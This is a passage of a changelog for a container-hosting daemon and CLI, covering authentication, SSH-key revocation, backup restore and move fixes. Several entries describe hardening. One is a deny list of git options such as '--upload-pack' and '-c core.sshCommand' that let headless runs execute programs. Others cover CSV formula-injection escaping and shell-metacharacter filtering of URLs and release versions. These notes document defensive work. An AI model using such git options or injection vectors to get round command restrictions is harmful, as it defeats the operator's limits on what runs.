- **Command mode's tool-access guarantee is stated precisely** (#3424, clarifies the v0.123.0 command-mode entry, #3322). A command-mode run (`StartBoxRunRequest.command`, `containarium code run --command`) takes from the box's recorded tool-access level the run user and that level's sudo grant. The engine's allow/deny tool policy applies to engine runs only, so a caller holding the command-mode scope can run any program the run user can, also on a box recorded at a restrictive level. Behaviour is unchanged; the `command` proto comment, the generated API docs and `docs/BOX-RUN-API.md` now say so, and a test pins it.

### Fixed

- **`sync-accounts` and the daemon's startup account sync no longer re-add revoked SSH keys from the box** (#3395, follow-up to #3347 / #3390). Both seeded the host account from the box's own `authorized_keys`, which revoking a key never edits, so a revoked key could come back. They now drop keys the `ssh_keys` registry marks revoked (a key with no registry row is still seeded; a box whose keys are all revoked gets no account). If the registry cannot be queried, no owner account is restored: `sync-accounts` says so and exits non-zero, and the daemon logs a warning at startup and carries on serving. The filter is shared as `sshauthz.DropRevokedKeys`, and `container.OwnerSyncOptions.KeyFilter` is now required.
- **A CPU request of `NaN`, `Inf` or an out-of-range number such as `1e30` is now refused** (#3439). On Incus boxes these passed CPU parsing and their int64 conversion overflowed: on amd64 they became `limits.cpu=-9223372036854775808` with a 1ms quota, which the CPU admission gate counted as 0.01 cores. Create and resize now refuse a numeric request that is NaN, infinite or above 65536 cores. CPU-set notation is unchanged.
- **The SSH login audit no longer stops recording logins after New Year** (#3436). auth.log and dropbear stamps carry no year, and the collector gave every line the current one, so December's lines read in early January were dated eleven months ahead. Those logins were recorded a second time, and the box's high-water mark moved to the future date, so every later login on the box was skipped until the daemon restarted. A stamp now gets the latest year in which it is not in the future (24h slack for zone offsets and clock skew), which also reads a Feb 29 line in the following year.
- **`golang.org/x/crypto` is bumped to the fixed release for GO-2026-5932** (#3465). The advisory is in a module the daemon requires; `govulncheck` reports the vulnerable code is not called, but a fixed version exists and the release gate refuses an available fix that is not applied.
- **`containarium list --format yaml` no longer prints tenant-controlled values raw** (#3454, follow-up to #3343). Container names, states, addresses, CPU/memory and label keys and values (flat and `--group-by` output) that contain control characters such as ESC, CR or LF are now emitted as double-quoted YAML scalars (`\x1b`, `\r`, `\n` escapes), so they cannot drive the terminal and parsing the output returns the original value. Ordinary values print exactly as before; JSON output already escaped control characters.
- **The host status probe reported the root disk instead of the Incus storage pools** (#3449). The disk figure the cloud actuation client sends (`TotalDiskGB`/`AvailDiskGB`) came from `statfs` of `/var/lib/incus`, so a host whose pools live on another disk reported far less capacity than `containarium backends profile`, which sums the pools. The probe now uses the same pool sum (total = sum of pool `Space.Total`, available = total minus sum of `Space.Used`), and falls back to the old `statfs` figure when the Incus daemon is unreachable, there are no pools, or the pools report no capacity.
- **More CLI tables no longer print tenant-supplied text raw** (#3453, follow-up to #3343). `secrets list` names, the `token list-revoked` reason, `snapshot list` and `volume list` names (and volume pool), `ssh list` key names, `agent list` and `crew list` ids, skills and descriptions, the `scale-down status` box name, and the `audit query` username and resource columns now pass through the same control-character escape as the other tables. ESC, CR, LF and NUL print as `\x1b`, `\r`, `\n`, `\x00`; clean values print unchanged. `audit query --raw` is not changed yet.
- **The OTel collector ran unauthenticated when auth was required but no bearer was available** (#3443). See Upgrading.
- **A route added right after the passthrough store installed late could be deleted, and a failed replay of remembered deletes was silent** (#3441, follow-up to #3407). The install now replays the deletes it remembered before the passthrough RPCs go live, so a box recreated under a remembered name keeps a route added right after the install. A replay that fails for a box logs its own warning naming the box, saying its rows remain and will be reconciled, and the install log line counts the failures. The other remembered boxes are still cleaned. A failed replay is not retried.
- **`StartBoxRun` command mode no longer reads `code.json`, and a blank command is refused** (#3422, #3423; follow-ups to #3322). A box with a corrupt or unknown-version `~/.containarium/code.json` could not run a plain command, although command mode is documented as not consulting that file; it now reads only `$HOME`, while engine runs still fail on a bad file as before. A whitespace-only `command` was treated as no command, so with a `prompt` it silently started an engine run and with `timeout_seconds` it blamed the wrong field; it now returns `InvalidArgument: command must not be blank`. The `timeout_seconds` range is checked before the "applies to command only" rule, so a negative value without a command reports the range error.
- **The tracker store no longer holds the opt-in self-restart while it waits on a secrets store refused by configuration** (#3387, follow-up to #3378). The tracker store installs only after the secrets store, so with `CONTAINARIUM_REQUIRE_ENVELOPE=true` and no KMS backend the tracker stayed pending on an ordinary error and still held the restart, and the daemon never restarted. While the secrets store's last attempt was a configuration refusal, the tracker now reports its wait as a configuration refusal too. It stays pending and `NOT_SERVING` and is still retried, but it no longer holds the restart. When the secrets store is only waiting on Postgres, has not been attempted yet, or failed to open, the tracker still holds the restart. Once the secrets store installs, the tracker installs in the same attempt.
- **Container label routes were served without authentication** (175a1dfd). See Upgrading.
- **The ClamAV report CSV export returned every tenant's reports to any valid token** (7d5aca91). See Upgrading. Cells that begin
  with `=`, `+`, `-` or `@` are now prefixed so spreadsheets do not treat them as formulas.
- **Self-host SSH authorization accepted any registered key for any live account** (ca3db394). See Upgrading.
- **Sentinel request signatures did not cover the query or body** (4cbd9e8c). See Upgrading.
- **A negative `limit` in `GetConnections` crashed the daemon, and a panic in any gRPC handler terminated the process** (fb5aae13).
  `limit < 0` is now `InvalidArgument`, and recovery interceptors turn a handler panic into an `Internal` error (logged with a
  stack) on the main gRPC server, the cluster CA listener, the sentinel ssh-ban and ssh-upstream sockets and the agent-box spawn
  socket.

- **`--peers` rules now live in one place** (#3426, follow-up to #3324). `NewPeerPool` builds its static peers from `ParseStaticPeers`, so a pool built outside the daemon's boot path also rejects one address listed under two ids (before, every container on that peer was listed twice). A trailing blank entry or an exact repeated entry on `--peers` no longer logs a warning at every start. Ids that differ only by case (`Backend-B`, `backend-b`) are now rejected, since `move --target` resolves an id against one incus remote name. An invalid `--peers` still stops the daemon at boot; for any other `NewPeerPool` caller an invalid list now yields no static peers (with one warning) instead of a partial set.
- **`containarium code run --command` no longer mis-frames, shortens or silently fails** (#3425, follow-up to #3322). `--output-format-stream-json` is now refused together with `--command`: it selected framed capture for a stream-json consumer although a shell command's output is not JSON. `--timeout` rounds a fractional value up to whole seconds (`1500ms` runs for 2 s, before it was cut at 1 s), and the 1 h cap is checked after rounding. A box without a `timeout` command now fails the run at once with a message in the log naming the missing GNU coreutils `timeout`, exit code 127, instead of a bare "not found"; the command is never started without its time budget. This is detected when the run starts on the box, not as a start-time API error, because the run is spawned detached.
- **RPCs that checked only role or tenant now also require a token scope** (#3419). Mutating and privileged ContainerService, NetworkService, egress-policy and RetentionService RPCs take the matching `:read`/`:write` scope; retention writes take the new `retention:write` scope; the mutating anonymous-box RPCs hold a scoped token to its scope even as admin. Unscoped tokens are unaffected unless strict-scopes mode is on. The cloud control plane's token needs `anon:admin` (and `anon:door` for ensure) or to be unscoped.
- **Collaborators and self-host SSH authorization recover in-process after a degraded start** (#3330; part of #2855, on the #3326 helper). The collaborator store, the `ssh_keys` registry and the self-host SSH decider used to install only if Postgres answered at boot, after a 5 x 3 s retry that also delayed startup, and stayed off until a restart. They are now one late-install family with the readiness entry `containarium.collaborators`. While Postgres is down, `AddCollaborator`, `RemoveCollaborator` and `ListCollaborators` answer `UNAVAILABLE` for a box on this backend (before, a plain "collaborator management not enabled" error). Once Postgres answers, the store and collaborator manager install with no restart. On the LXC runtime the registry is then created and backfilled from `/home`, and the self-host decider is set once the backfill succeeds, only on a daemon with no cloud enrollment. A failed backfill at startup is now retried in-process instead of leaving the decider off until a restart. On a late install the registry is also reconciled (decision Q14 on #3335): key removals during the window did not reach the absent registry, and the decider checks only that the login's account holds some key, not the offered one, so a removed key could still be allowed. Rows for keys that no account holds are now revoked. Rows stay active while any account's `authorized_keys` cannot be read. The startup collaborator retry is gone and the helper's backoff owns retries.
- **A box deleted before the passthrough route store installs no longer keeps its forwarding rules** (#3407; part of #3335). While Postgres was down after a degraded start, container delete skipped removing the box's TCP/UDP passthrough routes. Once the store installed, the sync job's first pass kept or re-added host forwarding rules for the deleted box. The daemon now remembers such deletes and removes their routes when the store installs, before the sync job starts. Boxes that still exist keep their routes. The list is held in memory, so a daemon restarted before the store installs still leaves those rows, as before #3333.
- **CLI tables no longer print tenant-supplied text raw** (#3343, CLI half). Container names and labels, app and route domains, collaborator and backup user names, SSH session logins and targets, security finding subjects and evidence, tracker connection, label and issue fields, gateway model ids, cluster and runner names, and the `traffic find` box column now pass through the same control-character escape that `security exec-events` uses. ESC, CR, LF, TAB and other controls print as `\x1b`, `\r`, `\n`, `\t`, so a tenant value cannot clear the operator's terminal or forge a table row. Clean values print unchanged; `--json` output is untouched. The `audit query` detail column still folds whitespace to a space and now escapes the remaining controls. Server log lines are not changed yet.
- **Auto-update authenticates the sentinel's checksum and version** (#3420). The sentinel signs `/containarium/checksum` and `/containarium/version`; the daemon verifies them before downloading or running anything. A host holding a sentinel key refuses unsigned answers; a host with no key warns once; `CONTAINARIUM_AUTO_UPDATE_REQUIRE_SIGNED=1` refuses unsigned answers everywhere.

## [0.125.0] - 2026-11-02

### Upgrading

- **The sentinel now verifies each backend's SSH host key, and refuses new SSH logins without a pin file** (#3362, refs #3348). Keysync-generated routes reference `/etc/sshpiper/known_hosts`, which an operator must install through a trusted channel BEFORE upgrading the sentinel: the enforce-mode router rejects an absent, empty or unreadable file, and the legacy `ignore_hostkey` can no longer bypass the pins. A sentinel upgraded without the file refuses new connections through it, even for authorized users. Provisioning and the maintenance sequence (stop ingress, install pins, upgrade and regenerate, verify, resume) are in `docs/architecture/sentinel-backend-host-keys.md`. Daemon-only hosts are not affected. Manually maintained unpinned YAML routes outside keysync need the same migration.
- **Install the managed toolchain on each Incus host** if it is not already there (still needed since v0.123.0; a binary-only upgrade does not install it). See `docs/MANAGED-TOOLCHAINS.md`; this release logs a startup warning and `containarium doctor` reports it when none is active.

### Fixed

- **Headless runs can no longer run a program through `git fetch` or `git clone` arguments** (#3397, follow-up to #3385). The allow rules for `git fetch *` and `git clone *` also matched `--upload-pack=<cmd>`, which makes git run the given program, and `-c`/`--config` on clone, which sets configuration such as `core.sshCommand`. The run command now also refuses, for `fetch` and `clone` and also after a leading `-C`, `--git-dir=` or `--work-tree=`: `--upload-pack` and `--receive-pack`, `--config` and `--config-env`, and for `clone` also `-u`, `-c` and `--template`. The words are refused anywhere in the arguments, and in the abbreviated spellings git accepts (`--upl`, `--conf`) and in short options bundled in front of `-u` or `-c` (`-qu`). Plain `git fetch origin` and `git clone <url> <dir>` still run. The check is conservative: a clone argument that begins with `-u` or `-c` is refused even when it is not an option.
- **A store family refused by configuration no longer holds the opt-in self-restart** (#3378, decision Q9 on #3335). With `CONTAINARIUM_RESTART_ON_POSTGRES_RECOVERY=1`, the daemon waited for every pending late-install family before restarting, so a family that refuses by design never let it restart. One example is the tenant secrets store with `CONTAINARIUM_REQUIRE_ENVELOPE=true` and no KMS backend. A family can now report a configuration refusal as a typed result. A family whose last attempt was refused stays pending and `NOT_SERVING` and is still retried, but it no longer holds the restart. A family whose last attempt failed on a connection or open error still holds it. The secrets store reports the envelope-without-KMS refusal this way, and the refusal is logged when the family enters that state instead of on every retry. The tracker store waits on the secrets store and still holds the restart while it waits.

- **A sentinel's `--watch-spot-vm` now restarts a Spot VM that was preempted** (#3377). The watcher listed only `compute.instances.stop`, `.start` and `.delete` zone operations, but GCE records a Spot preemption as its own operation, `compute.instances.preempted`, so no event was ever raised and a preempted watched VM stayed down until someone started it. The watcher now lists and maps that operation, and the recovery loop also reads the VM's status about once a minute when no event has arrived, so any other missed event still ends in a restart; an outage found that way is counted and reported through the alert webhook like an event-driven one.

- **Core Caddy discovery no longer matches a tenant container named like a caddy** (#3371). `containarium portforward setup/remove` auto-detected the core Caddy as the first container whose name contained `caddy`, so a tenant container with `caddy` in its name could be picked and the host's forwarding rules pointed at it. Discovery now goes through the core role label, and the fallback for pre-label core containers matches the exact core Caddy container name rather than a substring. This fallback is shared, so the daemon's own core-Caddy lookup is hardened the same way. With no core Caddy running, the error is still `no running Caddy container found`.
- **Release workflows validate the dispatched version and publish only on a tag push** (#3344, same class as #1602). `release.yml` and `distros-py-release.yml` wrote the `workflow_dispatch` version (or a pushed tag name) to `GITHUB_OUTPUT` and into `sed` and `helm` commands unchecked, so a value with a newline or shell or sed metacharacters could forge outputs or alter those commands. Each now runs `scripts/ci/validate-release-version.sh` before using the version and fails unless it is `MAJOR.MINOR.PATCH` with an optional pre-release suffix. The publish and sign jobs in `release.yml` also require `github.event_name == 'push'`, so dispatching a run on a tag ref can no longer publish. `scripts/ci/test-validate-release-version.sh` runs in the workflow-lint lane.
- **`sidecars.yml` and `containarium-daemon.yml` validate the dispatched version and publish only on a tag push** (#3396, follow-up to #3344). Both took the `workflow_dispatch` version unchecked into image tags and `GITHUB_OUTPUT`, and their push, sign and scan steps were guarded on the ref alone, so a dispatch run on a tag ref could satisfy the guard. Each tag-derivation step now runs `scripts/ci/validate-release-version.sh` before using the version and fails unless it is `MAJOR.MINOR.PATCH` with an optional pre-release suffix, and every publish, sign and scan condition also requires `github.event_name == 'push'`. Tag-push releases are unchanged. `scripts/ci/test-dispatch-workflow-guards.sh` runs the real tag-derivation steps against malicious versions in the workflow-lint lane.
- **`containarium recover` no longer re-adds revoked SSH keys** (#3347). Revoking a key edits the host account file and the `ssh_keys` registry but not the box's own `authorized_keys`, so recovery, which seeds the rebuilt host account from the box, could bring a revoked key back. Recovery now drops every key the registry marks revoked before creating the account. A key with no registry row is kept (it predates the registry). If the registry cannot be reached, owner accounts are not restored and the command says so, rather than restoring unfiltered keys; fix the database and re-run. A box whose keys are all revoked is not restored. Not covered: `containarium sync-accounts` and the daemon's startup account sync seed the same way and are unchanged.
- **Headless runs no longer stop on `git -C <dir> ...`** (#3385). A run's allow rules matched only `git <subcommand>`, so `git -C <dir> rev-parse HEAD`, `git --git-dir=... status` and `git --work-tree=... status` fell to an approval prompt that nobody answers. The same already-allowed subcommands now also run after a leading `-C <dir>`, `--git-dir=` or `--work-tree=`. The run command also passes deny rules that win over those allows: `push`, `remote`, `-c`, `--exec-path`, `--upload-pack`, `--receive-pack` and `--config-env` stay refused after a leading option. The check is conservative, so a harmless argument that equals one of those words is refused too. Ending a run with the refused command and rule as its stated cause is not part of this change.

### Added

- **The security, pentest and ZAP scanners recover in-process after a degraded start** (#3332; part of #2855, on the #3326 helper). A daemon that started while Postgres was down used to run without the ClamAV scan store, the pentest scanner and the ZAP scanner until it was restarted, and each of the three dialled its own Postgres pool. Each enabled scanner is now a late-install family with its own readiness entry: `containarium.security`, `containarium.pentest` and `containarium.zap` (`/v1/health?service=…`). Its service is registered whenever Postgres is configured and the scanner is not disabled; while the store is absent every store-backed RPC (scan triggers, reports, findings, suppressions, configuration, tool installs, opt-ins) answers `UNAVAILABLE` and the entry is `NOT_SERVING`. Once Postgres answers the store and manager install in the running daemon over the shared pool, the entry turns `SERVING`, and the scanner loop starts once with the daemon's serving context, with no restart. At boot the three share one pool instead of three. A scanner disabled with `--disable-security-scanner`, `--disable-pentest-scanner` or `--disable-zap-scanner` registers no service and no readiness entry and is never pending. The security scanner and the pentest manager need an Incus client; without one the install is a configuration refusal (decision Q9 on #3335): the family stays `NOT_SERVING` and is retried, but it does not hold the opt-in self-restart. The pentest and ZAP managers now read the route store through the live accessor from #3331, so routes become scan targets once the route store installs, and the pentest server is armed with the audit store, and the security server with the peer pool, after a late install as after boot. Known limit: the security CSV export on the HTTP gateway is still registered only when the store is present at boot.
- **Passthrough routes recover in-process after a degraded start** (#3333; part of #2855, on the #3326 helper). A daemon that started while Postgres was down kept its passthrough route store and sync job off until it was restarted. Meanwhile an add or enable was written straight to the host's forwarding rules without being saved, and the sync job removed it after the next restart. The store is now a late-install family with the readiness entry `containarium.passthrough` (`/v1/health?service=containarium.passthrough`). While it is `NOT_SERVING`, every passthrough RPC (list, add, update, enable, disable, delete) answers `UNAVAILABLE` and changes nothing (decision Q13 on #3335). This also applies to recipe deploys that expose a TCP/UDP port. Once Postgres answers, the store installs in the running daemon and the entry turns `SERVING`. Container delete gets the store too, so it removes the container's passthrough routes again. The sync job starts once, stops when the daemon shuts down, and no restart is needed. A daemon with no Postgres configured still writes the host rules directly, as before.
- **Alerting and the credential-expiry watch install in the running daemon after a degraded start** (#3334, part of #2855). The alert rule store, its rules manager and the webhook delivery store, and the credential-expiry watch, used to stay off until a restart when Postgres was down at startup. They now install in-process once Postgres answers, over the shared recovery pool, with readiness entries `containarium.alerts` and `containarium.credential_watch` (`NOT_SERVING` until then). Meanwhile the alert-rule, alerting-config and delivery-list RPCs answer `UNAVAILABLE` and `GetAlertingInfo` reports alerting disabled. The rules are synced once on install, as at boot. The watcher starts exactly once and reads its last-seen state from Postgres first, so an expiry alerted before the outage is not sent again. A webhook delivery made before the store installs is not buffered (decision Q15 on #3335): it is logged as an `alert_delivery_unrecorded` line and counted, and the install line reports the count. Without VictoriaMetrics (alerts) or the daemon config store (watch) the family does not exist and is not pending. A missing Incus client refuses the alert install by configuration, so it does not hold the opt-in self-restart. The threat-detection notifier's delivery store is unchanged and stays restart-only (decision Q1). At startup, a failed alert or watch delivery-store init now retries the whole family instead of running without delivery records.
- **`containarium backup verify` verifies a whole-box backup** (#2802, slice 3 of #2372). For a BOX record, `VerifyBackup` decrypts the backup with the caller's age identity, restores it into a daemon-managed scratch box (`containarium-verify-…`), reads the restored box back, and compares every regular file and hard link with the manifest of SHA-256 digests written at create time. The scratch box is deleted on every path, including a failure; a scratch box that cannot be deleted fails the verification and is named. A tampered backup is a FAILED result whose check names the cause: `integrity` (checksum), `decrypt` (identity), `restore` (archive content against its manifest), or `manifest` (a file in the restored box). The comparison is capped at 15 minutes (decision Q-C on #2809); a capped run is the new `VERIFICATION_RESULT_INCOMPLETE` with its coverage, never a pass, and the CLI exits non-zero and lists it as `INCOMPLETE`. The verifier token stays tenant-bound (#2401): `target_username` must be the backup's own tenant, for admins too. The `verify_backup` MCP tool reports the same result. The outcome is recorded on the backup like a database verification.
- **A revoked model-gateway token is rejected again once the revocation list installs in the running daemon** (#3365, follow-up to #3328). After a degraded start the gateway's jti check and key-owner cutoffs used to take the store only at startup, so a revoked gateway token was accepted until a restart. The gateway now reads the installed store on every call. Owner cutoffs recorded in memory during the window are written into Postgres at install, keeping the latest cutoff per owner so an earlier one never narrows a later one; if the copy fails, nothing is swapped and the install is retried. The expired-row cleanup loop now starts from the install, exactly once. Accepted limit: until the store installs, a revoked gateway token is still accepted (fail-open window, decision Q11 on #3335); the window ends at install, and readiness `containarium.revocation` shows `NOT_SERVING` meanwhile.
- **`containarium backup restore --box`: restore a whole-box backup from the CLI, and the `restore_box_backup` MCP tool** (#3358). `containarium backup restore --box <box> --backup <id> [--as <new-box>] [--force] --age-identity-file <file>` restores into a new, stopped box. `--as` defaults to `<box>-restored`, and `--force` replaces a stopped box only. The CLI first checks that the record is a whole-box backup of `<box>`. The age identity is read from the file, never from argv, and is not sent over a cleartext connection to a remote host. The database restore flags are usage errors with `--box`. The platform MCP tool `restore_box_backup` (scope `backups:write`) is a thin wrapper over the same Go function, `client.RestoreBoxBackupFromFile`, so the CLI and the agent surface cannot drift.
- **The daemon restores a whole-box backup into a new box** (#3357, remainder of #2801). `RestoreBoxBackup` now runs instead of answering `Unimplemented`. The stored archive's checksum is verified, it is decrypted with the caller's age identity, and it streams through the Incus import seam into a new, stopped box. Memory does not grow with the box's size: a 128 MiB box restores with the live heap growing by about 5 MiB in the unit test. Every file is digested on the way and compared with the backup's manifest. The manifest entry is not passed to Incus, and Incus receives the end of the archive only after the manifest matches. Hard links, modes and xattrs pass through unchanged. The box is imported under a temporary name onto the pool its archived config names, then renamed to the target. A target that exists is refused without `force` (`ALREADY_EXISTS`). A running target is refused even with `force` (`FAILED_PRECONDITION`). With `force`, a stopped target is deleted only after the new box has been fully imported, so a failed restore keeps it. A missing, malformed or wrong age identity fails before any box exists (`INVALID_ARGUMENT`), and the identity never appears in an error or a log line. A tampered backup (a checksum, age authentication or manifest mismatch) fails with `DATA_LOSS`. Any failure after the import starts deletes the half-imported box, so no partial box is left. A restore takes the same per-box claim as a backup (`ABORTED` while one runs). Authorization fails closed (decision Q4 on #3325): the caller must be authorized for both the backup's tenant and the target box. A non-admin token can therefore restore only into a box named for its own tenant, and the default target `<source box>-restored` works for admins only. The Incus backend gains `RenameInstance`. The CLI follows in #3358.
- **API contract for restoring a whole-box backup into a box** (#3356). New `BackupService.RestoreBoxBackup` RPC (`POST /v1/backups/{id}/restore-box`) with `target_box` (optional, defaults to `<source box>-restored`), `force` (replaces a stopped box only; a running box is always refused) and `age_identity` (used once, never stored or logged). Typed gRPC and HTTP client methods are included. The restore itself is the #3357 entry above. `RestoreBackup` and its database restore contract are unchanged.
- **A host with no managed toolchain release now says so before a `BUILD_TOOLS` run is refused** (#3360). Since v0.123.0 those runs need a host toolchain release, and a binary-only upgrade does not install one. The daemon logs a `WARNING: managed toolchain` line at startup on an Incus host with no active release (and the active release and arch when there is one); `containarium doctor` prints a `Managed toolchain` section (advisory, the exit code is unchanged and the cloud's `self_check_ok` is not affected); `scripts/redeploy-workhorse.sh` prints the release in `status` and warns after a successful `deploy` (the deploy still succeeds). The `HOST_MANAGED_TOOLCHAIN_MISSING` refusal now names `docs/MANAGED-TOOLCHAINS.md`.

### Changed

- **The sentinel authenticates the backend as well as the user** (#3362). Generated routes require the pin file described under Upgrading and the enforce-mode router passes its pins to the existing upstream verifier; host matching is exact on endpoint and port (including tunnel-loopback ports), and keys rotate by publishing the old and new key together and replacing the file atomically.
- **`containarium login` opens the browser on Windows without going through cmd.exe** (#3349). The login URL, which comes from the login server's response, was launched with `cmd /c start`, so cmd.exe parsed it and an `&` in the URL was treated as a command separator. Windows now uses `rundll32 url.dll,FileProtocolHandler`. On every platform the URL is also checked before launch: it must be https (http only for a loopback host), have a host, and contain no whitespace, control characters or `& | ^ " < > ; `` ` ``. A URL that fails the check is not launched; the CLI prints it and asks you to open it manually, as it already does when the launch fails. Exploiting this needed a malicious or compromised login endpoint.

### Documentation

- **Release-engineering notes** (#3384, #3402, #3307). The changelog and architecture notes for the gateway revocation recovery were corrected; `aquasecurity/trivy-action` is pinned to a release commit; and a verification harness, `managed-key-verify.yml`, checks managed-key detection against published releases (not a required check).
- **The upgrade notes now include the managed toolchain install** (#3361). v0.123.0 started refusing `BUILD_TOOLS` runs on Incus hosts with no managed toolchain release, but its notes listed the feature only under Added. Its **Upgrading** section now names the install step, `docs/UPGRADE-AND-ROLLBACK.md` has a "Managed toolchain" section and a post-upgrade check, and the release PR checklist in `docs/RELEASE-PROCESS.md` now asks whether a release needs a host-side step.

## [0.124.0] - 2026-11-01

### Upgrading

- **Cookie-authenticated REST mutations need a trusted origin** (#3338). A POST/PUT/PATCH/DELETE carried only by the session cookie is now refused with 403 unless the browser sends `Sec-Fetch-Site: same-origin` or its `Origin` is in `CONTAINARIUM_ALLOWED_ORIGINS`. A web console served from a different origin than the API (a separate hostname, a dev server) must have that origin in `CONTAINARIUM_ALLOWED_ORIGINS` before upgrading, or its state-changing requests will start failing with 403. Bearer-token clients (CLI, MCP, scripts) and read-only requests are unchanged. The full entry is under Fixed.
- **`HOST_MANAGED_TOOLCHAIN_MISSING`** (#3363). A `BUILD_TOOLS` run on a host with no managed toolchain installed is refused with this typed precondition reason. v0.123.0 added the toolchain requirement (a binary-only upgrade does not install it: see `docs/MANAGED-TOOLCHAINS.md`); install it on each host as part of the upgrade.

### Added

- **The JWT revocation list recovers in-process after a degraded start** (#3328, #3366; on the #3326 late-install helper). A daemon that started while Postgres was down used to accept revoked tokens until it was restarted. The revocation store is now a late-install family with the readiness entry `containarium.revocation`: once Postgres answers it installs, and `TokenManager` and `AgentSkillServer` read it through atomic accessors. `TokensService` is registered unconditionally through a stand-in whose RPCs answer `UNAVAILABLE` until the store installs (with no Postgres at all it used to answer `Unimplemented`). While the store is absent, tokens are validated without the revocation check and readiness shows `NOT_SERVING`. The model gateway's jti check and owner cutoffs took the store only at startup when this shipped; that was addressed in #3365 (see Unreleased).

### Fixed

- **Cookie-authenticated REST mutations now require a trusted origin** (#3338). A state-changing request (POST/PUT/PATCH/DELETE) carried only by the session cookie is refused with 403 unless the browser marks it `Sec-Fetch-Site: same-origin` or its `Origin` is in the `CONTAINARIUM_ALLOWED_ORIGINS` list (the CORS list). `SameSite=Lax` alone did not stop a same-site sibling host from forging these. Bearer-header requests and read-only methods are unchanged.
- BUILD_TOOLS runs now return a typed `HOST_MANAGED_TOOLCHAIN_MISSING` precondition reason when the host managed toolchain release is explicitly absent.

- **`containarium move` no longer fails at the cutover when the container was already stopped.** The cutover stops the source before its final copy and only tolerated Incus's older "is not running" wording, so a container that idle auto-sleep or an operator had stopped failed with `The instance is already stopped` (Incus 7 wording) after its copy had already succeeded. Both wordings now count as stopped. A stopped container is still started on the target by the adopt step.
- **`containarium move` now reads the adopt reply correctly, so a finished move is no longer rolled back with `target returned empty new IP`.** The source asks the target to adopt the copied container and reads its new address from the reply. It decoded the reply with `encoding/json` into the generated struct, whose tags are snake_case, but the target answers through grpc-gateway in protobuf JSON (`newIpAddress`), so the address silently decoded to empty, and the move rolled back after the copy, the refreshes and the adopt had all worked. The pre-flight reply for encrypted containers had the same decode and read `canResolve` as false. Both now use `protojson`, which reads either spelling and ignores fields a newer peer has added.

## [0.123.3] - 2026-11-01

### Added

- **The tenant secrets store recovers in-process after a degraded start** (#3327; part of #2855, on the #3326 helper). With Postgres down at startup the secret RPCs answer `UNAVAILABLE` and the new readiness entry `containarium.secrets` (`/v1/health?service=containarium.secrets`) is `NOT_SERVING`; once Postgres answers, the store is installed in the running daemon, the entry turns `SERVING` and the secret RPCs work, with no restart. The late install runs the same open path as boot: the master key is loaded or created at the same path, the KMS status reported by `GetKMSStatus` is set (it was blank while degraded), and with `CONTAINARIUM_REQUIRE_ENVELOPE=true` and no KMS backend the install refuses, so the store stays off and the RPCs keep answering `UNAVAILABLE`; the helper keeps retrying and the entry stays `NOT_SERVING`. A store that failed to open at a healthy startup is retried the same way. Components wired before the store existed — notification channels, the model gateway's per-owner key verbs and key resolver, backup recipient lookup, and the file-mode secrets reconciler — read the store on every call, so they pick up a late install too.
- **Tracker connections recover in-process after a degraded start** (#3329; part of #2855, on the #3326 helper, after #3327). `TrackerService` is now registered on every daemon, so with Postgres down at startup its RPCs answer `UNAVAILABLE` (before, they were not registered at all) and the new readiness entry `containarium.tracker` (`/v1/health?service=containarium.tracker`) is `NOT_SERVING`. Once Postgres answers and the secrets store is installed, the tracker store is installed in the running daemon with what boot wires alongside it — the dispatcher's run starter, and the agent server's tracker-connection check and lineage-reservation sweep — the entry turns `SERVING`, and a connection can be created and issues dispatched, with no restart. Tracker credentials live in the secrets store, so the tracker store stays off (and its entry `NOT_SERVING`) for as long as the secrets store is not installed, including at a healthy startup where only the secrets store failed to open.

### Fixed

- **After a degraded start, the JWT revocation list now installs in the running daemon once Postgres answers, and revoked tokens are rejected again without a restart.** It used to be wired with the audit store, so a daemon that started while Postgres was down accepted revoked tokens until it was restarted. The TokensService is now always registered and answers `UNAVAILABLE` until the store installs. While it is missing, tokens are still validated without the revocation check. The new readiness entry `containarium.revocation` reports `NOT_SERVING` and the daemon logs the state once. The audit store still needs a restart, and the model gateway's own token and key-owner revocation checks took the store only at startup when this shipped (#3328; addressed in #3365, see Unreleased).
- **`containarium move` no longer freezes a running container during its pre-copy refreshes, and a stuck snapshot delete can no longer hold up the success response.** The delta refreshes run while the container is still serving traffic, but Incus freezes a running source for the transfer on storage that cannot send a snapshot unless `--allow-inconsistent` is given, so each refresh could be an outage before the cutover that the reported downtime did not count. The pre-copy refreshes now pass the flag. The final refresh runs after the source stops, so it stays consistent and does not. The best-effort `incus snapshot delete` calls on the success path now have a two-minute deadline.
- **`containarium move` no longer fails at the end of a move because the adopted container has no IP address yet.** The adopting daemon starts the container and used to read its address once, right away; a container is running before its DHCP lease exists, so a move that had copied everything correctly still failed at the last step. It now waits up to a minute for the address and reports a timeout clearly.
- **A failed `containarium move` now removes the copy it made on the target.** After the cutover stopped the source, a failure rolled the source back by restarting it but left the target's copy in place, so the tenant could end up running on both backends at once and a retry hit an existing name. The move now deletes its own copy (stopping it first) before it restarts the source. It does this only after its first copy succeeded, because until then it cannot tell its own instance from an existing container of the same name, so a move that fails at the first copy deletes nothing on the target.

## [0.123.2] - 2026-10-31

### Fixed

- **Sentinel SSH routes verify backend host keys** (refs #3348). Generated routes use operator-provisioned `/etc/sshpiper/known_hosts`, and the enforce-mode router passes those pins upstream instead of returning an empty trust set. Missing or empty trust files fail closed. Provision trusted backend keys for each actual SSH endpoint before upgrading; keysync never learns host keys from its HTTP response.

- **`containarium move` no longer fails at the first delta refresh with `--refresh can only be used with instances`.** Each delta and the final cutover copy ran `incus copy <container>/<snapshot> <remote>:<container> --refresh`, and Incus accepts `--refresh` only for an instance source, so the move stopped right after the initial copy and left a partial copy on the target. The refresh now copies the instance itself, which carries the sync snapshots so a btrfs or zfs source can still send an increment. Those sync snapshots reach the target with the copy, so a successful move now also deletes them there; before, they would have stayed and pinned disk. The new tests run the real command line against an `incus` stand-in that applies Incus's rule.
- **`containarium move` now creates the tenant's network ACL on the target before the first copy.** A tenant container's NIC names its guard ACL, and Incus refuses to create the copied instance when that ACL does not exist on the destination (`Network ACL "containarium-tenant-..." does not exist`), so the first copy of any tenant container failed. The move now reads the ACLs the container's NICs name and creates each on the target, empty and deny-all by default; the target daemon's guard reconciler fills in the rules for the tenant's members on that host. An ACL that already exists is left alone. If the ACLs cannot be prepared, the move stops before copying anything.

## [0.123.1] - 2026-10-31

### Fixed

